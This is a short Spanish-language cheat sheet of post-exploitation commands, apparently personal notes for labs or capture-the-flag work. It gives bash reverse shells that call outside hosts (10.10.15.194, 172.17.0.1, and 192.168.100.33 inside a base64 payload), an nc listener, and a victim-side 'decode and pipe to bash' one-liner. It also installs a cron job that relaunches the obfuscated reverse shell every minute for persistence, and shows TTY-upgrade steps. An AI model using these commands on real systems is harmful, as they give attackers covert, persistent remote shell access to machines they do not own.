Tratamientos 



script /dev/null -c bash

ctrl z 

stty raw -echo; fg 

reset xterm 

stty rows 44 columns 184 

expórt TERM=xterm

---

Atacante:

::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::
echo 'bash -i >& /dev/tcp/10.10.15.194/4444 0>&1' | base64

bash -c 'bash -i >& /dev/tcp/10.10.15.194/4444 0>&1'
::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::

-------------------------------------
nc -lvnp
-------------------------------------
Maquina victima:


::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::
echo 'YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjEwMC4zMy80NDQ0IDA+JjEK' | base64 -d | bash
::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::

para ganar persistencia no importa que, se podria usar una tare cron al momento de iniciar, unicamente estarias a la escucha por un puerto determinado
esto debe ser con la misma ip, debido a que el hash es distinto por cada ip privada, publica,suerte :)


::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::
echo '* * * * * echo 'YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjEwMC4zMy80NDQ0IDA+JjEK' | base64 -d | bash' > /tmp/mycron.sh 
crontab /tmp/mycron.sh
::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::


-------------------------------------------
 UPGRADE DE SHELL (reverse shell dumb → TTY)
-------------------------------------------

python3 -c 'import pty;pty.spawn("/bin/bash")'

Ctrl+z 

stty raw -echo; fg
export TERM=xterm
export SHELL=bash


___________________________________________________________________________________________

.gif 


echo -n '/bin/bash -i >& /dev/tcp/172.17.0.1/4646 0>&1' | base64  

L2Jpbi9iYXNoIC1pID4mIC9kZXYvdGNwLzE3Mi4xNy4wLjEvNDY0NiAwPiYx






